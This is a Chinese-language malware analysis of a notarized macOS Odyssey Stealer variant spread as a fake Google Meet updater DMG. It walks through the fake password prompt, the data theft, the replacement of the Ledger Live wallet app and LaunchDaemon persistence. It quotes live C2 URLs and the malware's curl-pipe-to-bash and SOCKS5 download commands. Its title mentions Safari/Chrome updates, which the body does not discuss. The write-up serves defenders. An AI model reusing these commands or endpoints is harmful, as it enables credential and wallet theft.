# [事件] macOS假Safari与Chrome更新DMG图文诱右键打开并弹Technician Panel假密码框

* **攻击类型**：macOS 伪装应用更新社会工程诱导 + SwiftUI 伪装界面 / AppleScript 假系统密码框凭据窃取（Credential Phishing / Infostealer + 持久化后门）
* **活跃时间与地区**：2025 年 7 月（Jamf Threat Labs 于 2025 年 7 月 16 日披露）· 全球 macOS 终端用户；报告共披露至少 3 个同源签名的在野窃密样本，同时指出该演进分支借鉴了此前与朝鲜（DPRK）威胁行为体相关的部分战术特征。
* **涉事软件与样本**：
  * **伪装应用与载体**：通过 DMG 磁盘镜像分发，主分析样本伪装为 Google Meet 更新程序 `Gmeet_updater.app`（同时在野还发现伪装为 `SoftMine`、`TradingView` 的同源样本）；针对性窃取 Safari、Chromium 系浏览器（Chrome、Brave、Edge、Opera）、Firefox/Waterfox 及桌面加密钱包（Electrum、Exodus、Atomic、Ledger Live）数据，并会替换 `/Applications/Ledger Live.app`。
  * **恶意家族**：Odyssey Stealer（与 Moonlock 同期披露的 Atomic Stealer / AMOS 最新后门化变种具有高度相似特征）。
  * **签名与公证信息**：使用有效的 Apple 开发者团队 ID `A2FTSWF4A2` 完成代码签名（Code-Signed）与苹果公证（Notarized），经 Jamf Threat Labs 举报后相关证书已被苹果吊销。
  * **C2 与载荷分发地址**：`hxxps[:]//allteching.xyz/auto`（二阶段 AppleScript 下载源）、`hxxp[:]//45.146.130.131/log`（窃密压缩包回传接口）、`hxxp[:]//45.146.130.131/otherassets/ledger.zip`（恶意替换版 Ledger Live）、`hxxp[:]//45.146.130.131/otherassets/plist`（LaunchDaemon 持久化执行脚本）、`http://45.146.130.131/v1/bot/joinsystem/`（主机注册）、`http://45.146.130.131/api/v1/bot/actions/[BOT_ID]`（指令轮询）、`http://45.146.130.131/api/v1/bot/repeat/[USERNAME]`（重复任务脚本下发）、`http://45.146.130.131/otherassets/socks`（Golang SOCKS5 代理木马）。
  * **关键 SHA-256 哈希**：`dec750b9d596b14aeab1ed6f6d6d370022443ceceb127e7d2468b903c2d9477a`（已签名并公证的 Mach-O 样本）。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：挂载伪装更新 DMG 与右键绕过 Gatekeeper 引导

* **行为序列与强迫交互**：
  1. 攻击者通过磁盘镜像（DMG）在野分发多个经有效 Apple Developer ID（Team ID：`A2FTSWF4A2`）签名且通过苹果公证的恶意软件，其中主分析样本内含伪装为 Google Meet 更新程序的 `Gmeet_updater.app`（另发现至少两款分别名为 `SoftMine` 与 `TradingView` 的同源公证样本）。
  2. 尽管该样本已具备合法签名与公证（通常可直接绕过 macOS Gatekeeper 与 XProtect 的初始拦截），攻击者在 DMG 挂载窗口中仍沿用了经典的背景图诱导手法，指引受害者使用右键点击（Right-click）并在菜单中选择 `"Open"` 来启动 `Gmeet_updater.app`——该手法通常用于在 macOS Sonoma 及更低版本上绕过未签名应用的 Gatekeeper 拦截，报告认为这种品牌文案与安装体验未对齐的搭配反映了攻击者急促打包（rushed or careless repackaging）的特征。
* **真实诱骗原话 / 界面文案**：

> **【DMG 背景图右键启动引导】**
> * `"Open"`（右键菜单选择“打开”以启动 `Gmeet_updater.app`）
>
> **【原文转述话术】**
> * 样本通过 DMG 镜像将应用命名为 `"Gmeet_updater.app"` 伪装为 Google Meet 应用更新程序，并以经典右键 `"Open"` 背景图文指引用户手动放行启动。

#### 阶段 2：弹出 SwiftUI 伪装界面并静默拉取动态 AppleScript 载荷

* **行为序列与强迫交互**：
  1. 受害者启动样本后，与早期直接内嵌脚本的 AMOS/Odyssey 变种不同，该样本首先启动一个使用 SwiftUI 构建的原生外观应用界面，伪装成 `"Technician Panel"`（技术员面板），借高度贴近系统原生风格的 UI 增强社会工程学可信度，诱导用户继续交互。
  2. 当用户在 `"Technician Panel"` 界面交互时，SwiftUI 应用在后台通过原生 Swift API 静默向远程服务器 `hxxps[:]//allteching.xyz/auto` 发起请求，动态拉取外置 AppleScript 载荷并保存至临时路径 `/var/folders/6y/y6cc4s9x77lfp_0dc6crzl8r0000gn/T/CFNetworkDownload_lgg1qR.tmp`。
  3. 下载完成后，应用调用 `chmod` 赋予该临时脚本可执行权限，随后通过 `sh` 在后台执行。
* **真实诱骗原话 / 界面文案**：

> **【SwiftUI 伪装界面标题】**
> * `"Technician Panel"`（技术员面板）

#### 阶段 3：假系统密码弹窗诱骗与本地密码校验

* **行为序列与强迫交互**：
  1. 动态加载并执行的混淆 AppleScript 首先创建临时目录（如 `/tmp//`），并检查用户目录下是否已存在先前运行留下的隐藏密码文件 `.pwd`。
  2. 若未检测到 `.pwd` 文件，脚本弹出伪装的 `"Application Helper"`（应用助手）AppleScript 系统风格对话框，诱导用户输入当前 macOS 用户的登录开机密码。
  3. 获取输入后，脚本在本地调用系统目录服务命令 `dscl . authonly` 核验受害者输入的开机密码是否正确，确保拿到真实有效的管理员/登录口令。
* **真实诱骗原话 / 界面文案**：

> **【AppleScript 假密码框标题 / 伪装名】**
> * `"Application Helper"`（应用助手——假系统认证弹窗，提示用户输入 macOS 登录密码）

#### 阶段 4：全量端侧窃密、应用替换与持久化后门驻留

* **行为序列与强迫交互**：
  1. **敏感数据收集**：确认密码后，脚本开始大范围采集端侧资产：
     * 浏览器凭据与会话：窃取 Safari、Chromium 系（Chrome、Brave、Edge、Opera）及 Firefox/Waterfox 的 Cookie、登录凭据和自动填充数据。
     * 桌面加密钱包：从 `~/Library/Application Support/` 典型路径提取 Electrum、Exodus、Atomic 与 Ledger Live 的钱包数据。
     * 本地文件与系统钥匙串：扫描 Desktop 和 Documents 目录下的 `.txt`、`.pdf`、`.wallet`、`.key` 等敏感文件，尝试读取登录钥匙串（login keychain）数据库、提取 Apple Notes 备忘录内容，并通过 `system_profiler` 采集系统硬件与环境元数据。
  2. **打包外传**：将收集到的全部数据压缩至 `/tmp/out.zip`，并上传至硬编码接口 `hxxp[:]//45.146.130.131/log`。
  3. **合法钱包应用替换**：检测 `/Applications/Ledger Live.app` 是否存在；若存在，则从 `hxxp[:]//45.146.130.131/otherassets/ledger.zip` 下载攻击者篡改过的未签名版本并覆盖替换原版应用。
  4. **Stage 2 持久化后门部署**：在 `/Library/LaunchDaemons/` 下植入随机命名的守护进程配置文件（如 `com.{random}.plist`），从 `hxxp[:]//45.146.130.131/otherassets/plist` 拉取第二阶段持久化 AppleScript，并将 C2 IP、用户名及分配的 Bot ID 写入用户主目录隐藏文件 `~/.botid`、`~/.chost`、`~/.username`，实现重启后持续受控、SOCKS5 代理隧道转发与远程自毁控制。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **签名公证与动态加载演进**：
  * 主样本 Mach-O 二进制（SHA-256：`dec750b9d596b14aeab1ed6f6d6d370022443ceceb127e7d2468b903c2d9477a`）连同 `SoftMine`、`TradingView` 等变种均由 Apple Developer Team ID `A2FTSWF4A2` 完成签名与公证，突破传统仅针对未签名程序的 Gatekeeper 静态门槛。
  * 一改早期 AMOS/Odyssey 将 AppleScript 静态硬编码于 Mach-O 内的做法，改由 SwiftUI 前台窗体触发原生网络请求从 `hxxps[:]//allteching.xyz/auto` 拉取脚本落盘至 `CFNetworkDownload_lgg1qR.tmp`，再由 `chmod` + `sh` 执行，降低主二进制的静态规则命中率。
* **高度混淆的 AppleScript 函数与环境指纹反分析**：
  * 一、二阶段 AppleScript 中的全部函数名均经过随机数字串重命名混淆（如报告中披露的 `f6072177340208237255`、`f3852609148770194821`、`f5313137926743508521`），并剔除注释以阻碍静态逆向。
  * 样本包含基础系统发现与环境指纹识别（采集序列号、判断是否运行于虚拟机及重复执行计数）；若判定主机属于安全研究分析环境而非真实受害者终端，则触发静默拉黑机制，跳过核心窃密行为，仅保留极简的 `LaunchDaemon` 驻留行为。
* **Stage 2 持久化与 C2 指令循环机制**：
  * 身份注册与存活标记：通过函数 `f6072177340208237255` 请求 `http://45.146.130.131/v1/bot/joinsystem/` 获取唯一标识并写入 `~/.botid`；持续检查 `~/.uninstalled` 标记文件状态。
  * 轮询与四类核心指令：通过 `f3852609148770194821` 持续轮询 `http://45.146.130.131/api/v1/bot/actions/[BOT_ID]`，支持以下远控动作：
    * `repeat`：执行 `curl -s http://45.146.130.131/api/v1/bot/repeat/[USERNAME] | bash &`，在后台拉取并管道执行任意 shell 脚本；
    * `doshell`：直接执行 C2 下发的指定 shell 命令；
    * `enablesocks5`：从 `http://45.146.130.131/otherassets/socks` 下载 Golang 编写的代理二进制至 `/tmp/socks`，执行 `chmod +x /tmp/socks` 后以 `/tmp/socks > /dev/null 2>&1 & disown` 在后台开启 SOCKS5 代理隧道以路由流量或渗透内网；
    * `uninstall`：通过 `f5313137926743508521` 向 `~/.uninstalled` 写入 `"+"` 并执行 `do shell script "exit 0"` 自终止退出。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Jamf Threat Labs: Uncovering New Insights on Odyssey Infostealer](https://www.jamf.com/blog/signed-and-stealing-uncovering-new-insights-on-odyssey-infostealer)
* 本地真实样本总库归档（SHA-256 `dec750b9d596b14aeab1ed6f6d6d370022443ceceb127e7d2468b903c2d9477a`）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/AmosStealer_dec750b9d596b14aeab1ed6f6d6d370022443ceceb127e7d2468b903c2d9477a.zip`；静态特征：gatekeeper_xattr_strip
